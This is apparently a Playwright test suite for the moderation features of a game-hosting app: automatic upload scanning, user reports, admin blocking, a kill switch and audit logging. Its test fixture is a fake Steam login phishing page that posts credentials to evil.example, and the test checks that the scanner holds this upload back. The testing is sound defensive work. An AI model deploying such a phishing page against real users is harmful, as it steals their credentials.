// Test für Missbrauchsschutz: automatische Prüfung, Melden, Grenzen, Admin-Bereich, Sperren, Notschalter
// und getrennte Domains (App auf localhost, Spiele auf 127.0.0.1).
// Start: node test/moderation.js   (eigener Server, leerer Datenordner; SHOTS=1 für Screenshots)
"use strict";
const { chromium } = require("playwright");
const { spawn } = require("child_process");
const fs = require("fs");
const os = require("os");
const path = require("path");
const assert = require("assert");
const WebSocket = require("ws");

const PORT = require("./port")();
const APP = `http://localhost:${PORT}`;
const GAMES = `http://127.0.0.1:${PORT}`;
const ROOT = path.join(__dirname, "..");
const FIXTURE = fs.readFileSync(path.join(__dirname, "fixtures", "example-game-artifact.html"));
const PHISH = `<!doctype html><html><head><title>Gratis Skins</title></head><body>
  <h1>Steam Login</h1><form action="https://evil.example/steal" method="post"><input name="u"><input type="password" name="p"><button>Anmelden</button></form></body></html>`;
const SHOTS = process.env.SHOTS ? path.join(ROOT, "screenshots") : null;
const ok = (m) => console.log("✓", m);
const shot = (page, name) => SHOTS && page.screenshot({ path: path.join(SHOTS, name) });
const H = { "x-requested-with": "app", "content-type": "application/json" };

// Login-Link einlösen wie die Bestätigungsseite (/auth/verify zeigt nur einen Knopf, erst der POST meldet an)
const redeem = (link) => { const u = new URL(link); return fetch(u.origin + "/auth/verify", { method: "POST", headers: { "content-type": "application/json", "x-requested-with": "app" }, body: JSON.stringify({ token: u.searchParams.get("token"), next: u.searchParams.get("next") }) }); };
async function login(email) {
  const r = await fetch(APP + "/auth/login", { method: "POST", headers: H, body: JSON.stringify({ email }) });
  const { devLink } = await r.json();
  const v = await redeem(devLink);
  const c = v.headers.get("set-cookie");
  return { cookie: c ? c.split(";")[0] : null, status: v.status, devLink };
}
const as = (cookie) => ({ ...H, cookie });
const upload = (key, body, title) => fetch(`${APP}/api/games?title=${encodeURIComponent(title)}`, { method: "POST", headers: { authorization: "Bearer " + key, "content-type": "text/html" }, body });
const report = (id, reason, cookie) => fetch(`${APP}/api/report/${id}`, { method: "POST", headers: cookie ? as(cookie) : H, body: JSON.stringify({ reason, text: "Test" }) });
const admin = (cookie, p, body, method = "POST") => fetch(APP + "/api/admin/" + p, { method: body ? method : "GET", headers: as(cookie), body: body ? JSON.stringify(body) : undefined }).then(async r => ({ status: r.status, ...(await r.json()) }));

(async () => {
  const dataDir = fs.mkdtempSync(path.join(os.tmpdir(), "moderation-test-"));
  const srv = spawn(process.execPath, ["server.js"], { cwd: ROOT, env: { ...process.env, PORT, DATA_DIR: dataDir, QUIET: "1", APP_ORIGIN: APP, GAMES_ORIGIN: GAMES }, stdio: ["ignore", "pipe", "inherit"] });
  await new Promise((res) => srv.stdout.on("data", (d) => String(d).includes("running") && res()));
  const browser = await chromium.launch();
  const errors = [];
  try {
    // Accounts: erster = Admin, dann Uploader und eine Mitspielerin mit Account
    const boss = await login("jason@example.com");
    const dev = await login("dev@example.com");
    const anna = await login("anna@example.com");
    const carl = await login("carl@example.com");
    const key = (await (await fetch(APP + "/api/key", { method: "POST", headers: as(dev.cookie) })).json()).apiKey;
    assert.equal((await admin(anna.cookie, "overview")).status, 403);
    ok("Nur Admins kommen in /api/admin");

    // 1. Getrennte Domains
    const clean = await (await upload(key, FIXTURE, "Example Game")).json();
    assert.ok(clean.url.startsWith(GAMES + "/g/"), clean.url);
    assert.equal(clean.status, "active");
    assert.equal((await fetch(GAMES + "/dashboard", { redirect: "manual" })).status, 404);
    assert.equal((await fetch(GAMES + "/api/me", { redirect: "manual" })).status, 404);
    const redir = await fetch(`${APP}/g/${clean.id}`, { redirect: "manual" });
    assert.equal(redir.status, 301);
    assert.equal(redir.headers.get("location"), `${GAMES}/g/${clean.id}`);
    ok("Spiele nur auf dem Spiele-Host, App-Seiten dort 404, /g/ auf App leitet um");

    // 2. Automatische Prüfung hält Phishing zurück
    const phish = await (await upload(key, PHISH, "Gratis Skins")).json();
    assert.equal(phish.status, "review");
    assert.equal((await fetch(phish.url)).status, 503);
    assert.ok(!(await (await fetch(APP + "/api/discover")).json()).games.some(g => g.id === phish.id));
    let notes = (await admin(boss.cookie, "notifications")).notifications;
    assert.ok(notes.some(n => n.kind === "scan" && n.gameId === phish.id));
    ok("Phishing-Upload wartet auf Freigabe, Admin benachrichtigt");

    // 3. Grenzen im Admin einstellbar
    const st = await admin(boss.cookie, "settings", { notifyAt: 2, autoHideAt: 3, reporterMinAgeHours: 0 }, "PUT"); // Test-Accounts sind frisch: hier sofort vertrauenswürdig
    assert.equal(st.settings.notifyAt, 2); assert.equal(st.settings.autoHideAt, 3);
    ok("Grenzen geändert: Benachrichtigung ab 2, offline ab 3");

    // 4. Melden über die Leiste im Spiel (Browser, ohne Account)
    const guests = await browser.newContext({ viewport: { width: 1100, height: 760 }, deviceScaleFactor: SHOTS ? 2 : 1 });
    const player = await guests.newPage();
    player.on("pageerror", (e) => errors.push(e.message));
    await player.goto(clean.url);
    await player.waitForFunction(() => { const b = document.getElementById("__hostbar"); const k = b && b.shadowRoot.querySelector("button"); return k && !k.hidden; }) // beigetreten (ohne ?room: Standard-Lobby);
    const bar = player.locator("#__hostbar");
    assert.match(await bar.evaluate(el => el.shadowRoot.textContent), /Hosted with Hostjam/);
    await shot(player, "moderation-1-spiel-leiste.png");
    const [form] = await Promise.all([guests.waitForEvent("page"), bar.locator(".report").click()]);
    form.on("pageerror", (e) => errors.push(e.message));
    await form.waitForURL(new RegExp(`^${APP}/report\\?game=${clean.id}`));
    await form.waitForSelector("input[value=scam]");
    assert.equal(await form.textContent("#title"), "Example Game");
    await form.check("input[value=scam]");
    await form.fill("#text", "Will meine Daten.");
    await shot(form, "moderation-2-melden.png");
    await form.click("#send");
    await form.waitForSelector("#result");
    ok("Melden-Link im Spiel öffnet Formular auf der App-Domain, Meldung angekommen");

    // Zweite Meldung (Anna) -> Benachrichtigung, dritte -> automatisch offline
    assert.equal((await report(clean.id, "hate", anna.cookie)).status, 201);
    notes = (await admin(boss.cookie, "notifications")).notifications;
    assert.ok(notes.some(n => n.kind === "reports" && n.gameId === clean.id));
    assert.equal((await fetch(clean.url)).status, 200);
    ok("Nach 2 Meldungen: Benachrichtigung, Spiel noch online");
    assert.equal((await report(clean.id, "other", boss.cookie)).status, 201);
    assert.equal((await fetch(clean.url)).status, 200, "anonym zählt nur halb: 2,5 Punkte reichen nicht");
    assert.equal((await report(clean.id, "other", carl.cookie)).status, 201);
    assert.equal((await fetch(clean.url)).status, 503);
    await player.waitForFunction(() => /allein spielbar/.test(document.getElementById("status").textContent), null, { timeout: 5000 });
    ok("Anonyme Meldung zählt halb; nach 3,5 Punkten automatisch offline, Spieler getrennt");

    // 5. Admin-Bereich im Browser: freigeben, dann sperren
    const ctx = await browser.newContext({ viewport: { width: 1280, height: 860 }, deviceScaleFactor: SHOTS ? 2 : 1 });
    const page = await ctx.newPage();
    page.on("pageerror", (e) => errors.push(e.message));
    // Eigene Dialoge (UI.ask/UI.confirm) statt prompt()/confirm(): Grund eintragen und bestätigen
    const answer = async (text) => { await page.waitForSelector("dialog.ui-dlg[open]"); if (text != null) await page.fill("#uiInput", text); await page.click("#uiOk"); };
    await ctx.addCookies([{ name: "sid", value: boss.cookie.split("=")[1], url: APP }]);
    await page.goto(APP + "/admin");
    await page.waitForFunction(() => document.getElementById("nReports").textContent === "4");
    await page.waitForSelector("#notifs .notif");
    await shot(page, "moderation-3-admin-uebersicht.png");
    await page.click('#tabs button[data-tab="reports"]');
    await page.waitForSelector(`#reports tr[data-report]`);
    assert.equal(await page.locator("#reports tr[data-report]").count(), 4);
    await shot(page, "moderation-4-admin-meldungen.png");
    await page.locator("#reports tr[data-report]").first().locator(".act-approve").click();
    await page.waitForFunction(() => !document.querySelector("#reports tr[data-report]"));
    assert.equal((await fetch(clean.url)).status, 200);
    ok("Admin gibt Spiel frei: wieder online, Meldungen abgewiesen");

    await page.click('#tabs button[data-tab="games"]');
    await page.locator(`#games tr[data-game="${phish.id}"] .act-approve`).waitFor();
    await page.locator(`#games tr[data-game="${clean.id}"] .act-block`).click();
    await answer("Test-Sperre");
    await page.waitForFunction((id) => document.querySelector(`#games tr[data-game="${id}"]`)?.textContent.includes("Blocked"), clean.id);
    assert.equal((await fetch(clean.url)).status, 410);
    await shot(page, "moderation-5-admin-spiele.png");
    ok("Admin sperrt Spiel: Link zeigt 410");

    // 6. Account sperren: Login, API und alle Spiele weg
    await page.click('#tabs button[data-tab="users"]');
    await page.locator(`#users tr[data-user="dev@example.com"] .act-block-user`).click();
    await answer("Phishing");
    await page.waitForFunction(() => document.querySelector('#users tr[data-user="dev@example.com"]')?.textContent.includes("Blocked"));
    assert.equal((await fetch(APP + "/api/games", { headers: { authorization: "Bearer " + key } })).status, 403);
    assert.equal((await fetch(phish.url)).status, 410);
    const again = await login("dev@example.com");
    assert.equal(again.cookie, null);
    assert.equal(again.status, 403);
    ok("Account gesperrt: kein Login, kein API-Zugriff, Spiele offline");
    await admin(boss.cookie, `users/${(await admin(boss.cookie, "users")).users.find(u => u.email === "dev@example.com").id}`, { action: "unblock" });
    await admin(boss.cookie, `games/${clean.id}`, { action: "approve" });
    assert.equal((await fetch(clean.url)).status, 200);

    // 7. Notschalter
    await player.goto(clean.url);
    await player.waitForFunction(() => /allein\. Teile|Spieler auf/.test(document.getElementById("status").textContent));
    await page.click('#tabs button[data-tab="overview"]');
    await page.fill("#killMsg", "Wir sind gleich wieder da.");
    await page.click("#killBtn");
    await answer(null);
    await page.waitForFunction(() => document.getElementById("kill").classList.contains("on"));
    const down = await fetch(clean.url);
    assert.equal(down.status, 503);
    assert.match(await down.text(), /gleich wieder da/);
    assert.equal((await upload(key, FIXTURE, "Neu")).status, 503);
    await player.waitForFunction(() => /allein spielbar/.test(document.getElementById("status").textContent), null, { timeout: 5000 });
    const ws = new WebSocket(`ws://127.0.0.1:${PORT}/ws?room=abc&game=${clean.id}`);
    const code = await new Promise((r) => ws.on("close", (c) => r(c)));
    assert.equal(code, 4004);
    await shot(page, "moderation-6-notschalter.png");
    await player.goto(clean.url);
    await shot(player, "moderation-7-wartung.png");
    assert.equal((await fetch(APP + "/dashboard")).status, 200);
    ok("Notschalter: alle Spiele 503 mit eigenem Text, Uploads pausiert, Spieler getrennt, App läuft weiter");
    await page.click("#killBtn");
    await page.waitForFunction(() => !document.getElementById("kill").classList.contains("on"));
    assert.equal((await fetch(clean.url)).status, 200);
    ok("Notschalter aus: Spiele wieder online");

    // 8. Protokoll
    const { audit } = await admin(boss.cookie, "audit");
    for (const a of ["scan-hold", "report", "auto-hide", "game-approve", "game-block", "user-block", "kill-on", "kill-off", "settings"])
      assert.ok(audit.some(x => x.action === a), "Protokoll fehlt: " + a);
    await page.click('#tabs button[data-tab="audit"]');
    await page.waitForSelector("#audit tr td");
    ok("Protokoll enthält alle Aktionen");

    assert.deepEqual(errors, []);
    ok("keine JavaScript-Fehler");
    console.log("\nAlle Prüfungen bestanden.");
  } catch (e) {
    console.error("\n✗", e.stack || e.message, "\nJS-Fehler:", errors);
    process.exitCode = 1;
  } finally {
    await browser.close();
    await new Promise((r) => { srv.once("exit", r); srv.kill(); }); // erst warten, sonst schreibt der Server noch in den Ordner
    fs.rmSync(dataDir, { recursive: true, force: true, maxRetries: 3 });
  }
})();
